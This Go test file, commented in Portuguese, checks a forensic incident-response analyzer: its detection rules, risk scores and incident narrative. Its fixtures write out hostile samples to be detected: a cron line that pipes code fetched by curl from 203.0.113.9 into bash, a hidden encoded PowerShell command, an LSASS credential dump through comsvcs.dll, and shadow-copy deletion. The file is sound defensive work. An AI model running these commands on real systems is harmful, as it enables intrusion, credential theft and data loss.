package analysis

import (
	"os"
	"path/filepath"
	"reflect"
	"strings"
	"testing"
	"time"

	"github.com/DanielDz21/pentefino-forense/internal/evidence"
)

// coletaFalsa monta uma coleta Linux mínima com os arquivos informados.
func coletaFalsa(t *testing.T, nome string, arquivos map[string]string) string {
	t.Helper()
	return coletaFalsaSO(t, "linux", nome, arquivos)
}

func coletaFalsaSO(t *testing.T, so, nome string, arquivos map[string]string) string {
	t.Helper()
	return coletaFalsaHost(t, so, "srv01", nome, arquivos)
}

func coletaFalsaHost(t *testing.T, so, host, nome string, arquivos map[string]string) string {
	t.Helper()
	dir := filepath.Join(t.TempDir(), nome)
	m := &evidence.Manifest{OS: so, Hostname: host, CaseID: nome, Privileged: true, Started: time.Now().UTC(), Finished: time.Now().UTC()}
	for rel, conteudo := range arquivos {
		p := filepath.Join(dir, filepath.FromSlash(rel))
		os.MkdirAll(filepath.Dir(p), 0o755)
		os.WriteFile(p, []byte(conteudo), 0o644)
		sum, n, _ := evidence.HashFile(p)
		m.Add(evidence.Entry{ArtifactID: rel, File: rel, SHA256: sum, Size: n, Status: evidence.StatusOK})
	}
	os.MkdirAll(dir, 0o755)
	if err := m.Write(dir); err != nil {
		t.Fatal(err)
	}
	return dir
}

const procHdr = "pid,ppid,nome,uid,inicio_utc,exe,exe_apagado,sha256_exe,cmdline,cwd\n"

func TestRegrasLinuxEBase(t *testing.T) {
	base := coletaFalsa(t, "base", map[string]string{
		"arquivos/etc/passwd":          "root:x:0:0:root:/root:/bin/bash\n",
		"processos/processos_proc.csv": procHdr + "1,0,systemd,0,2027-01-01T00:00:00Z,/usr/lib/systemd/systemd,false,aa,/sbin/init,/\n",
	})
	atual := coletaFalsa(t, "atual", map[string]string{
		"arquivos/etc/passwd":          "root:x:0:0:root:/root:/bin/bash\ntoor:x:0:0::/root:/bin/bash\n",
		"arquivos/etc/cron.d/x":        "* * * * * root curl http://203.0.113.9/a.sh | bash\n",
		"arquivos/etc/ld.so.preload":   "/usr/lib/libx.so\n",
		"processos/processos_proc.csv": procHdr + "1,0,systemd,0,2027-01-01T00:00:00Z,/usr/lib/systemd/systemd,false,aa,/sbin/init,/\n" + "900,1,implante,0,2027-01-02T10:00:00Z,/dev/shm/x (deleted),true,bb,/dev/shm/x,/\n",
	})
	iocs := filepath.Join(t.TempDir(), "iocs.txt")
	os.WriteFile(iocs, []byte("203.0.113[.]9 # servidor C2\n"), 0o644)

	r, err := Analisar(atual, Opcoes{Base: base, IOC: iocs}, "teste")
	if err != nil {
		t.Fatal(err)
	}
	quer := []string{"lnx.contas.uid0", "lnx.persistencia.cron", "lnx.persistencia.preload", "lnx.processo.exe_apagado", "ioc.ip", "base.novo"}
	tem := map[string]bool{}
	for _, a := range r.Achados {
		tem[a.Regra] = true
	}
	for _, q := range quer {
		if !tem[q] {
			t.Errorf("regra %s não disparou; achados: %v", q, tem)
		}
	}
	if r.Nivel != Critica || !r.Integro {
		t.Errorf("nível %v, íntegro %v", r.Nivel, r.Integro)
	}
	out := t.TempDir()
	arqs, err := r.Gravar(out, atual)
	if err != nil || len(arqs) < 5 {
		t.Fatalf("gravar: %v %v", err, arqs)
	}
	html, _ := os.ReadFile(filepath.Join(out, "relatorio.html"))
	if !strings.Contains(string(html), "Conta com UID 0") {
		t.Error("relatório não contém o achado de UID 0")
	}
	md, _ := os.ReadFile(filepath.Join(out, "comunicado_anpd_rascunho.md"))
	if !strings.Contains(string(md), "Resolução CD/ANPD nº 15/2024") {
		t.Error("rascunho ANPD incompleto")
	}
}

func TestCasarPadroesWindows(t *testing.T) {
	casos := map[string]Severidade{
		`powershell -nop -w hidden -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkA`: Alta,
		`rundll32.exe C:\Windows\System32\comsvcs.dll, MiniDump 624 C:\temp\l.dmp full`:                                   Critica,
		`vssadmin delete shadows /all /quiet`:           Critica,
		`C:\Windows\System32\svchost.exe -k netsvcs -p`: Info,
	}
	for cmd, sev := range casos {
		pp, ok := casar(padroesCmdWindows, cmd)
		got := Info
		if ok {
			got = pp.sev
		}
		if got != sev {
			t.Errorf("%q => %v, esperado %v", cmd, got, sev)
		}
	}
}

func TestRisco(t *testing.T) {
	casos := []struct {
		as    []Achado
		nota  int
		faixa string
	}{
		{nil, 0, "baixo"},
		{[]Achado{{Severidade: Media, Categoria: "execucao"}}, 15, "moderado"},
		{[]Achado{{Severidade: Critica, Categoria: "credenciais"}}, 70, "crítico"},
		{[]Achado{{Severidade: Alta, Categoria: "execucao"}, {Severidade: Alta, Categoria: "persistencia"}, {Severidade: Media, Categoria: "rede"}}, 40, "alto"},
		{[]Achado{{Severidade: Critica, Categoria: "a"}, {Severidade: Critica, Categoria: "b"}, {Severidade: Critica, Categoria: "c"}}, 100, "crítico"},
		{[]Achado{{Severidade: Critica, Categoria: "a", NaLinhaBase: true}}, 0, "baixo"},
	}
	for i, c := range casos {
		r := CalcularRisco(c.as, true)
		if r.Pontuacao != c.nota || r.Faixa != c.faixa {
			t.Errorf("caso %d: %d %s (%v), esperado %d %s", i, r.Pontuacao, r.Faixa, r.Componentes, c.nota, c.faixa)
		}
	}
}

func TestHistoriaDoIncidente(t *testing.T) {
	h := func(s string) *time.Time { x, _ := time.Parse(time.RFC3339, s); return &x }
	r := &Resultado{Integro: true, Nivel: Critica, Coleta: &evidence.Manifest{Privileged: true}, Achados: []Achado{
		{Regra: "p", Severidade: Alta, Titulo: "Tarefa agendada suspeita", Tecnica: "T1053.005", Categoria: "persistencia", Horario: h("2027-01-10T10:07:00Z"), Evidencias: []Evidencia{{Arquivo: "a", Trecho: "linha  com\n espaços"}}},
		{Regra: "e", Severidade: Critica, Titulo: "Força bruta seguida de login", Tecnica: "T1110", Categoria: "credenciais", Horario: h("2027-01-10T10:02:00Z")},
		{Regra: "x", Severidade: Alta, Titulo: "Envio para nuvem", Tecnica: "T1567", Categoria: "exfiltracao"},
		{Regra: "b", Severidade: Baixa, Titulo: "Contexto", Horario: h("2027-01-10T09:00:00Z")},
		{Regra: "lb", Severidade: Alta, Titulo: "Já existia", Tecnica: "T1543.003", NaLinhaBase: true, Horario: h("2027-01-01T00:00:00Z")},
		{Regra: "s", Severidade: Media, Titulo: "Sem técnica", Categoria: "ioc", Horario: h("2027-01-10T10:09:00Z")},
	}}
	hist := MontarHistoria(r)
	if hist == nil || len(hist.Passos) != 3 || len(hist.SemData) != 1 {
		t.Fatalf("história: %+v", hist)
	}
	if hist.Passos[0].FaseID != "acesso_inicial" || hist.Passos[1].FaseID != "persistencia" || hist.Passos[2].FaseID != "outros" {
		t.Errorf("ordem ou fase: %+v", hist.Passos)
	}
	if hist.Passos[1].Detalhe != "linha com espaços" || hist.SemData[0].FaseID != "exfiltracao" {
		t.Errorf("detalhe %q, sem data %+v", hist.Passos[1].Detalhe, hist.SemData)
	}
	if !reflect.DeepEqual(hist.Fases, []string{"Entrada", "Permanência na máquina", "Saída de dados", "Outros indícios"}) {
		t.Errorf("fases: %v", hist.Fases)
	}
	tudo := strings.Join(append(append([]string{}, hist.FazerAgora...), hist.NaoFazer...), "\n")
	for _, q := range []string{"Isole a máquina", "Troque as senhas", "mecanismos de permanência", "ANPD", "Não desligue"} {
		if !strings.Contains(tudo, q) {
			t.Errorf("providências sem %q", q)
		}
	}
	if strings.Contains(strings.Join(hist.Lacunas, "\n"), "como o acesso começou") {
		t.Error("há indício de entrada; a lacuna não deveria aparecer")
	}
	if !strings.Contains(strings.Join(hist.Lacunas, "\n"), "1 indício(s) não têm data") {
		t.Errorf("lacunas: %v", hist.Lacunas)
	}

	// só persistência, sem entrada e sem privilégio: as lacunas são ditas
	r2 := &Resultado{Integro: true, Nivel: Media, Coleta: &evidence.Manifest{}, Achados: []Achado{{Regra: "p", Severidade: Media, Titulo: "x", Tecnica: "T1547.001"}}}
	h2 := MontarHistoria(r2)
	lac := strings.Join(h2.Lacunas, "\n")
	if !strings.Contains(lac, "como o acesso começou") || !strings.Contains(lac, "sem privilégio") || len(h2.NaoFazer) != 0 {
		t.Errorf("lacunas %v, não fazer %v", h2.Lacunas, h2.NaoFazer)
	}
	// máquina limpa: sem história
	if MontarHistoria(&Resultado{Integro: true, Achados: []Achado{{Severidade: Baixa}, {Severidade: Alta, NaLinhaBase: true}}}) != nil {
		t.Error("máquina limpa não deveria ter história")
	}
}
